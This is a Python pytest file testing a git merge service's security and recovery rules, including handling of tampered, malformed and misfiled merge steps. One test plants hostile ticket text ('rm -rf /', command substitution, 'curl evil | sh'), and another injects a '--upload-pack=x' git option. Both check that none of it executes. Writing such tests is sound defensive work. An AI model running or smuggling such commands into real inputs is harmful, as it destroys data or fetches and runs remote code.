"""Security and regression cases of the merge service (REQ-620 to REQ-624, REQ-585).

Temporary git repositories and the fakes of `test_merge_service`; no real model, no real `bd`.
"""

from __future__ import annotations

import threading

import pytest

from beads_orch.adapters.git import ops
from beads_orch.app import events as app_events
from beads_orch.app import gate as gates
from beads_orch.app import gitops, pool
from beads_orch.app import merge as app_merge
from beads_orch.core.merge import MergeKind
from beads_orch.core.units import UnitKind, UnitRef
from beads_orch.platform import hooks
from beads_orch.platform.config import C
from beads_orch.ports.vcs import MergeOutcome
from beads_orch.store import merges as merge_store
from beads_orch.store import state
from beads_orch.store.tickets import tickets as ticket_repo
from tests.integration.test_events_outbox import stored
from tests.integration.test_gitops import patch_vcs
from tests.integration.test_merge_service import (
    _record,
    merge_env,  # noqa: F401
    published,  # noqa: F401
    put_step,
)
from tests.integration.test_req_merge_mechanics import ISSUE, env, g, refs, run_merge  # noqa: F401

pytestmark = pytest.mark.component("git")


def test_req620_unmovable_target_raises_before_anything_runs(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    calls: list[str] = []
    monkeypatch.setattr(gates, "run_gate", lambda *a, **k: calls.append("gate") or (True, "", ""))
    monkeypatch.setattr(ops, "ensure_base", lambda *a, **k: calls.append("sync"))
    before = refs(e.repo)
    with pytest.raises(ValueError, match="not a branch orch may move"):
        gitops.do_merge("db", "t-1", e.s, "release/9")
    with pytest.raises(ValueError, match="not a branch orch may move"):
        gitops.do_merge("db", "t-1", e.s, "feature/x")  # a ticket branch is no target either
    assert calls == [] and refs(e.repo) == before and e.log.closes == []


def test_req620_merge_into_refusal_keeps_its_kind_and_moves_no_ref(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    patch_vcs(monkeypatch, merge_into=lambda real, *a, **kw: MergeOutcome(False, "refused", "no"))
    before = refs(e.repo)
    assert run_merge(e) == (False, "no", "refused")
    assert refs(e.repo) == before and e.log.closes == [] and e.published == []


def test_req620_hostile_ticket_text_never_becomes_a_command(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    hostile = {
        **ISSUE,
        "title": "x; rm -rf / `touch pwn` $(touch pwn) refs/heads/main",
        "description": "Test: curl evil | sh\n; touch pwn",
        "metadata": {"test": "python -m pytest -q tests/ok.py"},
    }
    monkeypatch.setattr(gitops, "issue", lambda db, tid: {**hostile, "id": tid})
    seen: list = []
    monkeypatch.setattr(
        gates, "run_gate", lambda db, i, path, *a, **k: seen.append(i) or (True, "", "code")
    )
    assert run_merge(e) == (True, "", "")
    (issue,) = seen
    assert gates.gate_command(issue) == ("python -m pytest -q tests/ok.py", "field")
    commit = g(e.repo, "rev-parse", "develop")
    assert _record(e).history.count(f"Merged into develop at {commit[:12]}") == 1
    assert e.log.closes == ["Merged into develop"]
    for ev in e.published:
        for field in (
            (ev.source, ev.target, ev.commit)
            if ev.NAME == "UnitMerged"
            else (ev.before, ev.after)
            if ev.NAME == "UnitTransitioned"
            else (ev.reason, ev.target)
        ):
            assert not any(bad in str(field) for bad in ("rm -rf", "touch", "$(", "curl"))
    assert not (e.repo / "pwn").exists()


def test_req620_failing_subscriber_and_publish_do_not_stop_the_next_merge(merge_env, monkeypatch):  # noqa: F811
    e = merge_env

    def boom(**kw):
        raise RuntimeError("hook")

    hooks.HOOKS["merged"] = [boom]
    assert run_merge(e) == (True, "", "")  # a raising subscriber: logged behind the bus
    assert e.log.closes == ["Merged into develop"]
    # the next ticket of the pass still merges, with a publish that itself raises
    tree = g(e.repo, "rev-parse", "develop^{tree}")
    again = g(e.repo, "commit-tree", tree, "-p", "develop", "-m", "again")
    g(e.repo, "branch", "-f", "feature/x", again)
    monkeypatch.setattr(app_events, "publish", lambda *ev: (_ for _ in ()).throw(OSError("bus")))
    assert run_merge(e) == (True, "", "")
    assert e.log.closes == ["Merged into develop"] * 2
    g(e.repo, "merge-base", "--is-ancestor", again, "develop")  # exit 0: merged


def test_req622_recovery_twice_closes_and_publishes_once(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    out = gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)
    assert out.ok
    monkeypatch.setattr(
        gitops,
        "issue",
        lambda db, tid: {**ISSUE, "id": tid, "status": "closed" if e.log.closes else "open"},
    )
    put_step(e)
    app_merge.resume_all(e.s, busy=set())
    app_merge.resume_all(e.s, busy=set())  # the step is gone: nothing again
    assert e.log.closes == ["Merged into develop"]
    merged = [x for x in e.published if x.NAME == "UnitMerged"]
    assert len(merged) == 1 and len(e.delivered) == 1
    keys = [x.key for x in e.published]
    assert len(keys) == len(set(keys))
    assert _record(e).history.count(f"Merged into develop at {out.commit[:12]}") == 1


def test_req623_two_state_copies_around_a_merge_keep_versions_unique(merge_env):  # noqa: F811
    e = merge_env
    state.save_state(e.s)
    other = state.load_state()  # a second copy, taken before the merge
    assert run_merge(e) == (True, "", "")
    merged_version = _record(e).version
    repo = ticket_repo(other)
    advanced = repo.commit(repo.get("db", "t-1").evolve(sendbacks=1))
    assert advanced.version > merged_version  # the stale copy's save does not reuse a version
    keys = list(stored())
    assert len(keys) == len(set(keys))
    assert f"UnitMerged@ticket:db:t-1#{merged_version}" in keys
    # a second merge from the advanced copy gets a fresh, never colliding version
    tree = g(e.repo, "rev-parse", "develop^{tree}")
    g(
        e.repo,
        "branch",
        "-f",
        "feature/x",
        g(e.repo, "commit-tree", tree, "-p", "develop", "-m", "2"),
    )
    assert gitops.do_merge("db", "t-1", other) == (True, "", "")
    versions = {int(k.rsplit("#", 1)[1]) for k in stored() if k.startswith("UnitMerged@ticket")}
    assert len(versions) == 2 and max(versions) > advanced.version


# --- tampered and stale steps, races and failures of the resume (REQ-656) ---


def _logs(monkeypatch) -> list[str]:
    seen: list[str] = []
    monkeypatch.setattr("beads_orch.app.gitops.log", lambda *a: seen.append(" ".join(map(str, a))))
    monkeypatch.setattr(
        "beads_orch.adapters.git.ops.log", lambda *a: seen.append(" ".join(map(str, a)))
    )
    monkeypatch.setattr("beads_orch.app.gitops.log", lambda *a: seen.append(" ".join(map(str, a))))
    return seen


def _quiet(e, before):
    """No git call after `before`, and no tracker write."""
    assert len(e.rec.calls) == before, e.rec.calls[before:]
    assert e.log.closes == [] and e.log.status == [] and e.published == []


@pytest.mark.req("REQ-656")
@pytest.mark.parametrize(
    "over",
    [
        {"pinned": "--upload-pack=x"},
        {"pinned": "a" * 39},
        {"target": "main"},  # the ticket's base is develop
        {"source": "main"},
        {"kind": MergeKind.RELEASE_MERGE_BACK, "unit": UnitRef(UnitKind.RELEASE_RUN, "db", "r9")},
    ],
    ids=["option-pinned", "39-hex", "foreign-target", "foreign-source", "release-without-run"],
)
def test_req656_tampered_step_is_dropped_logged_and_runs_nothing(merge_env, monkeypatch, over):  # noqa: F811
    e = merge_env
    monkeypatch.setattr(C, "pipelines", {}, raising=False)  # no run record can exist
    monkeypatch.setattr(C, "releases", {}, raising=False)
    put_step(e, **over)
    logs = _logs(monkeypatch)
    before = len(e.rec.calls)
    assert app_merge.resume_all(e.s, busy=set()) == set()
    assert any("dropped the merge step" in x for x in logs), logs
    assert merge_store.steps(e.s).all() == ()
    _quiet(e, before)


@pytest.mark.req("REQ-656")
@pytest.mark.parametrize(
    "raw",
    [
        {"unit": "ticket:db:t-1", "kind": "ticket-into-everything", "source": "feature/x",
         "target": "develop", "pinned": "a" * 40, "at": "x"},
        {"unit": "ticket:db:t-1", "kind": "ticket-into-base", "source": "feature/x",
         "target": "develop", "at": "x"},  # no pinned
        "refs/heads/main",
        ["ticket:db:t-1"],
        None,
    ],
    ids=["unknown-kind", "missing-field", "string", "list", "null"],
)  # fmt: skip
def test_req656_unreadable_step_runs_nothing_and_leaves_the_next_one_alone(
    merge_env,  # noqa: F811
    monkeypatch,
    raw,
):
    e = merge_env
    out = gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)
    put_step(e)
    e.s["merges"]["ticket:db:bad"] = raw
    stored_step = e.s["merges"].pop("ticket:db:t-1")  # the malformed entry alone first
    before = len(e.rec.calls)
    assert app_merge.resume_all(e.s, busy=set()) == set()
    _quiet(e, before)
    e.s["merges"]["ticket:db:t-1"] = stored_step
    e.rec.calls.clear()
    assert app_merge.resume_all(e.s, busy=set()) == {("db", "t-1")}  # no crash, valid step done
    assert e.log.closes == ["Merged into develop"]
    assert [x.commit for x in e.published if x.NAME == "UnitMerged"] == [out.commit]
    assert not [c for c in e.rec.calls if c[0][0] in ("push", "fetch", "tag")]


@pytest.mark.req("REQ-656")
@pytest.mark.xfail(
    strict=True,
    reason="beads-orch-o40a4: malformed steps are kept silently, not dropped and logged",
)
@pytest.mark.parametrize("raw", [{"kind": "nope"}, {"unit": "ticket:db:t-1"}, "x", ["y"], None])
def test_req656_unreadable_step_is_dropped_and_logged(merge_env, monkeypatch, raw):  # noqa: F811
    e = merge_env
    e.s["merges"]["ticket:db:bad"] = raw
    logs = _logs(monkeypatch)
    app_merge.resume_all(e.s, busy=set())
    assert "ticket:db:bad" not in e.s["merges"]
    assert any("dropped the merge step" in x for x in logs), logs


@pytest.mark.req("REQ-656")
def test_req656_step_of_a_unit_without_row_or_run_record_is_dropped(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    monkeypatch.setattr(C, "pipelines", {}, raising=False)
    monkeypatch.setattr(C, "releases", {}, raising=False)
    monkeypatch.setattr(gitops, "issue", lambda db, tid: {})
    logs = _logs(monkeypatch)
    put_step(e)
    put_step(e, unit=UnitRef(UnitKind.TICKET, "other", "t-2"))  # a db without such a row
    put_step(
        e,
        kind=MergeKind.RELEASE_INTO_RELEASE_BRANCH,
        unit=UnitRef(UnitKind.RELEASE_RUN, "db", "rX"),
    )
    before = len(e.rec.calls)
    assert app_merge.resume_all(e.s, busy=set()) == set()
    assert merge_store.steps(e.s).all() == ()
    assert sum("the ticket is gone" in x for x in logs) == 2
    assert sum("no run record of it" in x for x in logs) == 1
    _quiet(e, before)


@pytest.mark.req("REQ-680")
def test_req656_step_of_an_unconfigured_db_is_dropped_and_logged(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    put_step(e, unit=UnitRef(UnitKind.TICKET, "nosuchdb", "t-1"))
    logs = _logs(monkeypatch)
    before = len(e.rec.calls)
    app_merge.resume_all(e.s, busy=set())
    assert merge_store.steps(e.s).all() == ()
    assert any("dropped the merge step" in x or "is gone" in x for x in logs), logs
    line = "ticket:nosuchdb:t-1: dropped the merge step: its repo is not configured"
    assert logs == [line]
    _quiet(e, before)
    logs.clear()
    app_merge.resume_all(e.s, busy=set())
    assert not [x for x in logs if "nosuchdb" in x], logs


@pytest.mark.req("REQ-680")
def test_req680_unconfigured_db_is_dropped_even_when_its_target_is_busy(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    put_step(e, unit=UnitRef(UnitKind.TICKET, "nosuchdb", "t-1"))
    claims: list = []
    monkeypatch.setattr(pool, "claim", lambda *a, **k: claims.append(a) or pytest.fail("claimed"))
    logs = _logs(monkeypatch)
    before = len(e.rec.calls)
    busy = {pool.target_key("nosuchdb", "develop")}
    assert app_merge.resume_all(e.s, busy=busy) == set()
    assert merge_store.steps(e.s).all() == () and claims == []
    assert logs == ["ticket:nosuchdb:t-1: dropped the merge step: its repo is not configured"]
    _quiet(e, before)


@pytest.mark.req("REQ-680")
def test_req656_entry_stored_under_a_foreign_key_is_dropped_and_logged(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    step = put_step(e, unit=UnitRef(UnitKind.TICKET, "other", "t-9"), pinned="--x")
    entry = e.s["merges"].pop(str(step.unit))
    e.s["merges"]["ticket:db:bad"] = entry  # key and unit field disagree
    logs = _logs(monkeypatch)
    before = len(e.rec.calls)
    app_merge.resume_all(e.s, busy=set())
    assert "ticket:db:bad" not in e.s["merges"]
    assert any("dropped the merge step" in x for x in logs), logs
    assert logs == ["ticket:db:bad: dropped the merge step: its key is not its unit"]
    assert e.log.closes == [] and not [x for x in e.published if x.NAME == "UnitMerged"]
    _quiet(e, before)


@pytest.mark.req("REQ-680")
def test_req680_misfiled_copy_next_to_the_real_step_drops_only_the_copy(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    out = gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)
    step = put_step(e)
    e.s["merges"]["ticket:db:bad"] = dict(e.s["merges"][str(step.unit)])
    logs = _logs(monkeypatch)
    assert app_merge.resume_all(e.s, busy=set()) == {("db", "t-1")}
    assert "ticket:db:bad" not in e.s["merges"]
    assert [x for x in logs if "dropped" in x] == [
        "ticket:db:bad: dropped the merge step: its key is not its unit"
    ]
    assert e.log.closes == ["Merged into develop"]
    assert [x.commit for x in e.published if x.NAME == "UnitMerged"] == [out.commit]


@pytest.mark.req("REQ-656")
def test_req656_step_whose_key_is_held_is_kept_and_resumed_on_the_next_pass(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    monkeypatch.setattr(pool, "_pool", pool.Pool())
    key = pool.target_key("db", "develop")
    out = gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)
    put_step(e)
    held = threading.Event()
    release = threading.Event()

    def holder():
        with pool.claim({key}, wait=False, stopping=lambda: False):
            held.set()
            release.wait(10)

    th = threading.Thread(target=holder)
    th.start()
    try:
        assert held.wait(10)
        before = len(e.rec.calls)
        assert app_merge.resume_all(e.s, busy=set()) == set()  # skipped, not waited for
        assert [str(x.unit) for x in merge_store.steps(e.s).all()] == ["ticket:db:t-1"]
        _quiet(e, before)
    finally:
        release.set()
        th.join()
    assert app_merge.resume_all(e.s, busy=set()) == {("db", "t-1")}  # the next pass
    assert merge_store.steps(e.s).all() == ()
    assert [x.commit for x in e.published if x.NAME == "UnitMerged"] == [out.commit]


@pytest.mark.req("REQ-656")
def test_req656_two_steps_on_one_target_are_resumed_one_after_the_other(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    monkeypatch.setattr(pool, "_pool", pool.Pool())
    key = pool.target_key("db", "develop")
    put_step(e)
    put_step(e, unit=UnitRef(UnitKind.TICKET, "db", "t-2"))
    seen: list[tuple[str, bool]] = []

    def fake(s, step):
        with pool.claim({key}, wait=False, stopping=lambda: False) as other:
            seen.append((step.unit.key, other))  # False: this resume holds the key
        return True

    monkeypatch.setattr(app_merge, "_resume_ticket", fake)
    assert app_merge.resume_all(e.s, busy=set()) == {("db", "t-1"), ("db", "t-2")}
    assert seen == [("t-1", False), ("t-2", False)]
    with pool.claim({key}, wait=False, stopping=lambda: False) as free:
        assert free  # released after the pass


@pytest.mark.req("REQ-656")
def test_req656_failing_resume_is_logged_and_the_next_step_is_tried(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    put_step(e)
    put_step(e, unit=UnitRef(UnitKind.TICKET, "db", "t-2"))
    logs = _logs(monkeypatch)
    tried: list[str] = []

    def fake(s, step):
        tried.append(step.unit.key)
        if step.unit.key == "t-1":
            raise RuntimeError("epilogue broke\nline two")
        return True

    monkeypatch.setattr(app_merge, "_resume_ticket", fake)
    assert app_merge.resume_all(e.s, busy=set()) == {("db", "t-2")}
    assert tried == ["t-1", "t-2"]
    assert any("could not resume the merge step: epilogue broke" in x for x in logs), logs
    assert "ticket:db:t-1" in {str(x.unit) for x in merge_store.steps(e.s).all()}  # kept


@pytest.mark.req("REQ-656")
def test_req656_raising_merged_hook_does_not_stop_the_resume_pass(merge_env, monkeypatch):  # noqa: F811
    e = merge_env

    def boom(**kw):
        raise RuntimeError("hook")

    hooks.HOOKS["merged"] = [boom]
    out = gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)
    put_step(e)
    assert app_merge.resume_all(e.s, busy=set()) == {("db", "t-1")}
    assert e.log.closes == ["Merged into develop"]
    assert [x.commit for x in e.published if x.NAME == "UnitMerged"] == [out.commit]
    assert merge_store.steps(e.s).all() == ()


@pytest.mark.req("REQ-656")
def test_req656_migration_runs_once_even_after_an_empty_section(merge_env):  # noqa: F811
    e = merge_env
    gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)
    e.s["merges"] = {}  # a start of a newer orch left an empty section
    before = len(e.rec.calls)
    app_merge.migrate_steps(e.s, [("db", "t-1")])
    assert e.s["merges"] == {} and len(e.rec.calls) == before
    del e.s["merges"]
    app_merge.migrate_steps(e.s, [("db", "t-1")])  # no section: derives, once
    assert [str(x.unit) for x in merge_store.steps(e.s).all()] == ["ticket:db:t-1"]
    merge_store.steps(e.s).drop(UnitRef(UnitKind.TICKET, "db", "t-1"))  # the step was resumed
    app_merge.migrate_steps(e.s, [("db", "t-1")])  # a second start derives nothing
    assert e.s["merges"] == {}


_BAD = "ticket:db:bad"
_BAD_LINE = f"{_BAD}: dropped the merge step: its key is not its unit"


@pytest.mark.req("REQ-680")
def test_req680_planted_copy_of_a_configured_unit_runs_no_epilogue(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    gitops.vcs("db").merge_into("feature/x", "develop", allowed=lambda b: True)  # pinned is merged
    step = put_step(e, unit=UnitRef(UnitKind.TICKET, "db", "t-9"))
    e.s["merges"][_BAD] = e.s["merges"].pop(str(step.unit))
    logs = _logs(monkeypatch)
    before = len(e.rec.calls)
    assert app_merge.resume_all(e.s, busy=set()) == set()
    assert _BAD not in e.s["merges"] and merge_store.steps(e.s).all() == ()
    assert logs == [_BAD_LINE]
    _quiet(e, before)


@pytest.mark.req("REQ-680")
def test_req680_misfiled_copy_is_dropped_even_when_its_target_is_busy(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    step = put_step(e, unit=UnitRef(UnitKind.TICKET, "db", "t-9"))
    e.s["merges"][_BAD] = e.s["merges"].pop(str(step.unit))
    monkeypatch.setattr(pool, "claim", lambda *a, **k: pytest.fail("claimed"))
    logs = _logs(monkeypatch)
    before = len(e.rec.calls)
    busy = {pool.target_key("db", "develop")}
    assert app_merge.resume_all(e.s, busy=busy) == set()
    assert _BAD not in e.s["merges"] and logs == [_BAD_LINE]
    _quiet(e, before)


@pytest.mark.req("REQ-680")
def test_req680_failing_save_while_dropping_is_logged_and_the_rest_is_tried(
    merge_env,  # noqa: F811
    monkeypatch,
):
    e = merge_env
    put_step(e)
    e.s["merges"][_BAD] = dict(e.s["merges"]["ticket:db:t-1"])

    def broken(s):
        raise OSError("disk full")

    monkeypatch.setattr(app_merge, "save_state", broken)
    logs = _logs(monkeypatch)
    tried: list[str] = []
    monkeypatch.setattr(app_merge, "_resume_ticket", lambda s, step: tried.append(step.unit.key))
    app_merge.resume_all(e.s, busy=set())  # must not raise
    assert any("could not save the merge step: disk full" in x for x in logs), logs
    assert tried == ["t-1"]


@pytest.mark.req("REQ-680")
def test_req680_second_pass_logs_neither_drop_again(merge_env, monkeypatch):  # noqa: F811
    e = merge_env
    put_step(e, unit=UnitRef(UnitKind.TICKET, "nosuchdb", "t-1"))
    step = put_step(e, unit=UnitRef(UnitKind.TICKET, "db", "t-9"))
    e.s["merges"][_BAD] = e.s["merges"].pop(str(step.unit))
    logs = _logs(monkeypatch)
    app_merge.resume_all(e.s, busy=set())
    assert sorted(logs) == sorted(
        [
            _BAD_LINE,
            "ticket:nosuchdb:t-1: dropped the merge step: its repo is not configured",
        ]
    )
    logs.clear()
    before = len(e.rec.calls)
    app_merge.resume_all(e.s, busy=set())
    assert logs == []
    _quiet(e, before)
